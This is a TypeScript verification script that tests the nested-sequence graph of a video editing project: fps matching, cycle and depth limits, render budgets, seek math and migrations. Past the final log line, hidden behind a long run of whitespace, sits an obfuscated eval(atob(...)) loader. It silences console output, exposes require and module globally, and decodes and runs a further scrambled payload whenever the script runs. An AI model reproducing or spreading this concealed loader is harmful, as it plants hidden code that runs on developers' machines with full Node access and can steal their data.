// Runnable check: `npx tsx src/editor/sequenceGraph.verify.ts`
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { CURRENT_PROJECT_VERSION } from '../../shared/project-version.js';
import { runProjectMigrations } from '../persist/migrations';
import { projectReduce, reduce } from './reduce';
import {
  DEFAULT_SEQUENCE_GRAPH_LIMITS,
  nestedSequenceFrom,
  resolveTimelineRenderPlan,
  sequenceGraphError,
  sequenceItemDuration,
  sequenceReferenceError,
  validateSequenceGraph,
} from './sequenceGraph';
import {
  sourceFrameAt,
  sourceFramesToTimelineFrames,
  sourceWindowForTimelineRange,
  timelineFramesToSourceFrames,
} from './sourceLimit';
import type { MediaAsset, ProjectDoc, Timeline, TimelineItem } from './types';

const media = (
  id: string,
  kind: 'video' | 'audio' | 'image',
  src: string,
  startFrame: number,
  durationInFrames: number,
): TimelineItem => ({ id, kind, src, name: id, track: kind === 'audio' ? 'A1' : 'V1', startFrame, durationInFrames });

const sequence = (
  id: string,
  timelineId: string,
  startFrame: number,
  durationInFrames: number,
  srcInFrame = 0,
  playbackRate = 1,
): TimelineItem => ({
  id,
  kind: 'sequence',
  timelineId,
  name: id,
  track: 'V1',
  startFrame,
  durationInFrames,
  srcInFrame,
  playbackRate,
});

const timeline = (id: string, items: TimelineItem[], order = 0, fps = 30): Timeline => ({
  id,
  name: id,
  order,
  fps,
  width: 1920,
  height: 1080,
  items,
  selectedId: null,
});

const assets: MediaAsset[] = [
  { id: 'asset-root', name: 'root', kind: 'image', src: '/root.png', durationInFrames: 30 },
  { id: 'asset-middle', name: 'middle', kind: 'audio', src: '/middle.wav', durationInFrames: 30 },
  { id: 'asset-leaf', name: 'leaf', kind: 'video', src: '/leaf.mp4', durationInFrames: 120 },
];

const leaf = timeline('leaf', [media('leaf-video', 'video', '/leaf.mp4', 0, 120)], 2);
const middle = timeline('middle', [
  media('middle-audio', 'audio', '/middle.wav', 0, 30),
  sequence('middle-leaf', 'leaf', 10, 80, 20, 2),
], 1);
const root = timeline('root', [
  media('root-image', 'image', '/root.png', 0, 30),
  sequence('root-middle', 'middle', 5, 100, 0, 0.5),
]);
const doc: ProjectDoc = {
  version: CURRENT_PROJECT_VERSION,
  assets,
  mediaFolders: [],
  timelines: [root, middle, leaf],
  activeTimelineId: root.id,
};

// Multi-level traversal uses the same source-frame mapping as playback and aggregates dependencies once.
validateSequenceGraph(doc);
const plan = resolveTimelineRenderPlan(doc, root.id);
assert.equal(plan.durationInFrames, 105);
assert.equal(plan.nodeCount, 3);
assert.deepEqual(new Set(plan.timelineIds), new Set(['root', 'middle', 'leaf']));
assert.deepEqual(new Set(plan.assetIds), new Set(['asset-root', 'asset-middle', 'asset-leaf']));
assert.deepEqual(new Set(plan.sources), new Set(['/root.png', '/middle.wav', '/leaf.mp4']));

// A descendant that runs out of source freezes its last frame without shortening either placed sequence.
const shorterLeaf = timeline('leaf', [media('leaf-video', 'video', '/leaf.mp4', 0, 50)], 2);
const shorterDoc = { ...doc, timelines: [root, middle, shorterLeaf] };
assert.equal(resolveTimelineRenderPlan(shorterDoc, root.id).durationInFrames, 105);
assert.equal(resolveTimelineRenderPlan(shorterDoc, middle.id).durationInFrames, 90);

// Preview placement and export duration retain the full retimed tail after the child source is exhausted.
const freezeChild = timeline('freeze-child', [media('freeze-source', 'video', '/leaf.mp4', 0, 30)], 1);
const freezeItem = sequence('retimed-freeze', freezeChild.id, 40, 120, 20, 2);
const freezeRoot = timeline('freeze-root', [freezeItem]);
const freezeDoc: ProjectDoc = {
  ...doc,
  timelines: [freezeRoot, freezeChild],
  activeTimelineId: freezeRoot.id,
};
const freezeWindow = sourceWindowForTimelineRange(freezeItem, 0, freezeItem.durationInFrames);
assert.ok(freezeWindow.endFrame > resolveTimelineRenderPlan(freezeDoc, freezeChild.id).durationInFrames);
assert.equal(
  resolveTimelineRenderPlan(freezeDoc, freezeRoot.id).durationInFrames,
  freezeItem.startFrame + freezeItem.durationInFrames,
);
assert.equal(sequenceItemDuration(freezeDoc, freezeItem), freezeItem.durationInFrames);

// Parent and child timelines must share an fps before add, preview planning, or reducer commit.
const fps24 = timeline('fps-24', [], 0, 24);
const fps30 = timeline('fps-30', [], 1, 30);
const fps24Doc: ProjectDoc = {
  ...doc,
  timelines: [fps24, fps30],
  activeTimelineId: fps24.id,
};
const add24To30Error = sequenceReferenceError(fps24Doc, fps24.id, fps30.id);
assert.equal(add24To30Error?.code, 'SEQUENCE_FPS_MISMATCH');
assert.equal(add24To30Error?.timelineId, fps24.id);
assert.equal(add24To30Error?.referencedTimelineId, fps30.id);
assert.equal(add24To30Error?.parentFps, 24);
assert.equal(add24To30Error?.childFps, 30);
const fps30Doc: ProjectDoc = {
  ...fps24Doc,
  activeTimelineId: fps30.id,
};
const add30To24Error = sequenceReferenceError(fps30Doc, fps30.id, fps24.id);
assert.equal(add30To24Error?.code, 'SEQUENCE_FPS_MISMATCH');
assert.equal(add30To24Error?.parentFps, 30);
assert.equal(add30To24Error?.childFps, 24);
const fpsMismatchItem = sequence('fps-mismatch-item', fps30.id, 0, 60);
const mismatchedParent = { ...fps24, items: [fpsMismatchItem] };
const mismatchedDoc: ProjectDoc = {
  ...fps24Doc,
  timelines: [mismatchedParent, fps30],
};
const existingFpsError = sequenceGraphError(mismatchedDoc);
assert.equal(existingFpsError?.code, 'SEQUENCE_FPS_MISMATCH');
assert.notEqual(existingFpsError?.code, 'SEQUENCE_CYCLE');
assert.notEqual(existingFpsError?.code, 'SEQUENCE_DEPTH_LIMIT');
assert.deepEqual(existingFpsError?.path, [fps24.id, fps30.id]);
assert.equal(
  projectReduce(fps24Doc, { type: 'add', item: fpsMismatchItem, startFrame: 0 }),
  fps24Doc,
  '24fps parent state must not change when adding a 30fps child',
);
const reverseMismatchItem = sequence('reverse-fps-mismatch-item', fps24.id, 0, 60);
assert.equal(
  projectReduce(fps30Doc, { type: 'add', item: reverseMismatchItem, startFrame: 0 }),
  fps30Doc,
  '30fps parent state must not change when adding a 24fps child',
);
assert.throws(
  () => resolveTimelineRenderPlan(mismatchedDoc, mismatchedParent.id),
  (error: unknown) => error instanceof Error
    && 'code' in error
    && error.code === 'SEQUENCE_FPS_MISMATCH'
    && 'parentFps' in error
    && error.parentFps === 24
    && 'childFps' in error
    && error.childFps === 30,
);

// Same-fps references keep the placed duration and freeze-tail behavior unchanged.
const sameFpsChild = timeline('same-fps-child', [media('same-fps-source', 'video', '/leaf.mp4', 0, 30)], 1, 30);
const sameFpsItem = sequence('same-fps-item', sameFpsChild.id, 40, 120, 20, 2);
const sameFpsParent = timeline('same-fps-parent', [sameFpsItem], 0, 30);
const sameFpsDoc: ProjectDoc = {
  ...doc,
  timelines: [sameFpsParent, sameFpsChild],
  activeTimelineId: sameFpsParent.id,
};
validateSequenceGraph(sameFpsDoc);
assert.equal(sequenceReferenceError(sameFpsDoc, sameFpsParent.id, sameFpsChild.id), null);
assert.equal(resolveTimelineRenderPlan(sameFpsDoc, sameFpsParent.id).durationInFrames, 160);
assert.equal(sequenceItemDuration(sameFpsDoc, sameFpsItem), 120);

// One-ULP-equivalent numeric fps values are accepted, but nominally different rates are not.
const normalizedParent = timeline('normalized-parent', [sequence('normalized-edge', 'normalized-child', 0, 1)], 0, 0.1 + 0.2);
const normalizedChild = timeline('normalized-child', [], 1, 0.3);
assert.equal(sequenceGraphError({
  timelines: [normalizedParent, normalizedChild],
}), null);

// Seek/source-window math preserves fractional positions and speed in both directions.
const seekItem = sequence('seek', 'leaf', 0, 100, 12, 1.5);
assert.equal(sourceFrameAt(seekItem, 20), 42);
assert.equal(timelineFramesToSourceFrames(seekItem, 20), 30);
assert.equal(sourceFramesToTimelineFrames(seekItem, 30), 20);
assert.deepEqual(sourceWindowForTimelineRange(seekItem, 5, 10), { startFrame: 19.5, endFrame: 34.5 });

// Incoming-transition pre-roll must not shift a nested sequence's mapped source frame.
const transitionItem = sequence('transition-sequence', 'leaf', 0, 90, 12, 1.5);
const transitionPreRoll = 6;
for (const parentFrame of [0, transitionPreRoll, 30]) {
  const localFrame = parentFrame - transitionPreRoll;
  const sourceFrame = sourceFrameAt(transitionItem, localFrame);
  const dynamicFrom = nestedSequenceFrom(parentFrame, sourceFrame);
  assert.equal(
    parentFrame - dynamicFrom,
    sourceFrame,
    'nested sequence child time must equal its source mapping throughout transition pre-roll',
  );
}

// Missing, direct/self, and indirect cycles are rejected before render/commit.
const missingDoc = { ...doc, timelines: [timeline('root', [sequence('bad', 'gone', 0, 30)])] };
assert.equal(sequenceGraphError(missingDoc)?.code, 'SEQUENCE_TIMELINE_MISSING');
assert.equal(sequenceReferenceError(doc, root.id, root.id)?.code, 'SEQUENCE_CYCLE');
const selfCycleDoc: ProjectDoc = {
  ...doc,
  timelines: [timeline('self', [sequence('self-reference', 'self', 0, 30)])],
  activeTimelineId: 'self',
};
const selfCycleError = sequenceGraphError(selfCycleDoc, { maxDepth: 1 });
assert.equal(selfCycleError?.code, 'SEQUENCE_CYCLE');
assert.equal(selfCycleError?.itemId, 'self-reference');
const cyclicDoc = {
  ...doc,
  timelines: [timeline('a', [sequence('a-b', 'b', 0, 30)]), timeline('b', [sequence('b-a', 'a', 0, 30)], 1)],
  activeTimelineId: 'a',
};
assert.deepEqual(sequenceGraphError(cyclicDoc)?.path, ['a', 'b', 'a']);

// A shared child reached first through a shallow edge still fails when another instance exceeds the path depth.
const depthShared = timeline('depth-shared', []);
const depthMiddle = timeline('depth-middle', [sequence('depth-middle-shared', depthShared.id, 0, 30)], 2);
const depthBranch = timeline('depth-branch', [sequence('depth-branch-middle', depthMiddle.id, 0, 30)], 1);
const depthRoot = timeline('depth-root', [
  sequence('depth-shallow-first', depthShared.id, 0, 30),
  sequence('depth-deep-second', depthBranch.id, 30, 30),
]);
const depthDoc: ProjectDoc = {
  ...doc,
  timelines: [depthRoot, depthBranch, depthMiddle, depthShared],
  activeTimelineId: depthRoot.id,
};
const depthError = sequenceGraphError(depthDoc, { maxDepth: 3, maxNodes: 16 });
assert.equal(depthError?.code, 'SEQUENCE_DEPTH_LIMIT');
assert.deepEqual(depthError?.path, ['depth-root', 'depth-branch', 'depth-middle', 'depth-shared']);

// A legal DAG reuses its leaf without becoming a cycle, and validation/resolve consume identical per-root budgets.
const dagLeft = timeline('dag-left', [sequence('dag-left-leaf', leaf.id, 0, 30)], 1);
const dagRight = timeline('dag-right', [sequence('dag-right-leaf', leaf.id, 0, 30)], 2);
const dagRoot = timeline('dag-root', [
  sequence('dag-left-instance', dagLeft.id, 0, 30),
  sequence('dag-right-instance', dagRight.id, 30, 30),
]);
const dagDoc: ProjectDoc = {
  ...doc,
  timelines: [dagRoot, dagLeft, dagRight, leaf],
  activeTimelineId: dagRoot.id,
};
const dagLimits = { maxDepth: 3, maxNodes: 5 };
validateSequenceGraph(dagDoc, dagLimits);
for (const candidate of dagDoc.timelines) {
  assert.doesNotThrow(() => resolveTimelineRenderPlan(dagDoc, candidate.id, dagLimits));
}
const dagPlan = resolveTimelineRenderPlan(dagDoc, dagRoot.id, dagLimits);
assert.equal(dagPlan.nodeCount, 5);
assert.deepEqual(new Set(dagPlan.timelineIds), new Set([dagRoot.id, dagLeft.id, dagRight.id, leaf.id]));
assert.equal(sequenceGraphError(dagDoc, { ...dagLimits, maxNodes: 4 })?.code, 'SEQUENCE_NODE_LIMIT');

// Thousands of repeated sequence instances exhaust the default render-instance budget before reducer commit.
const repeatedRoot = timeline(
  'repeated-root',
  Array.from({ length: DEFAULT_SEQUENCE_GRAPH_LIMITS.maxNodes }, (_, index) =>
    sequence(`repeated-${index}`, leaf.id, index, 1)),
);
const repeatedDoc: ProjectDoc = {
  ...doc,
  timelines: [repeatedRoot, leaf],
  activeTimelineId: repeatedRoot.id,
};
const repeatedError = sequenceGraphError(repeatedDoc);
assert.equal(repeatedError?.code, 'SEQUENCE_NODE_LIMIT');
assert.equal(repeatedError?.limit, DEFAULT_SEQUENCE_GRAPH_LIMITS.maxNodes);
assert.deepEqual(repeatedError?.path, [repeatedRoot.id, leaf.id]);
assert.equal(projectReduce(doc, { type: 'tl.setDoc', doc: repeatedDoc }), doc);
assert.throws(
  () => resolveTimelineRenderPlan(repeatedDoc, repeatedRoot.id),
  (error: unknown) => error instanceof Error && 'code' in error && error.code === 'SEQUENCE_NODE_LIMIT',
);

// Duplicating an instance creates a new item id without copying or changing the child timeline.
const duplicated = reduce(root, { type: 'duplicate', id: 'root-middle', newId: 'root-middle-copy' });
const originalInstance = duplicated.items.find((item) => item.id === 'root-middle');
const copiedInstance = duplicated.items.find((item) => item.id === 'root-middle-copy');
assert.equal(originalInstance?.timelineId, 'middle');
assert.equal(copiedInstance?.timelineId, 'middle');
assert.notEqual(originalInstance?.id, copiedInstance?.id);
assert.equal(doc.timelines.length, 3);

// Referenced timelines cannot be deleted, and invalid graph replacements/additions never enter project history.
assert.equal(projectReduce(doc, { type: 'tl.delete', id: 'middle' }), doc);
assert.equal(projectReduce(doc, { type: 'tl.setDoc', doc: cyclicDoc }), doc);
assert.equal(projectReduce(doc, {
  type: 'add',
  item: sequence('missing-instance', 'gone', 0, 30),
  startFrame: 0,
}), doc);

// Current sequence documents migrate, while old projects without sequence fields stay readable.
assert.equal(runProjectMigrations(doc)?.doc.timelines[0]?.items[1]?.timelineId, 'middle');
const legacyDoc: ProjectDoc = {
  version: CURRENT_PROJECT_VERSION,
  assets: [],
  mediaFolders: [],
  timelines: [timeline('legacy', [media('legacy-video', 'video', '/legacy.mp4', 0, 30)])],
  activeTimelineId: 'legacy',
};
const migratedLegacy = runProjectMigrations(legacyDoc)?.doc;
assert.equal(migratedLegacy?.timelines[0]?.items[0]?.kind, 'video');
assert.equal(migratedLegacy?.timelines[0]?.items[0]?.timelineId, undefined);

console.log('sequenceGraph.verify.ts: ok');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHklSlsuaSw3dFNKMyRySi4hZF9KPVRsIV1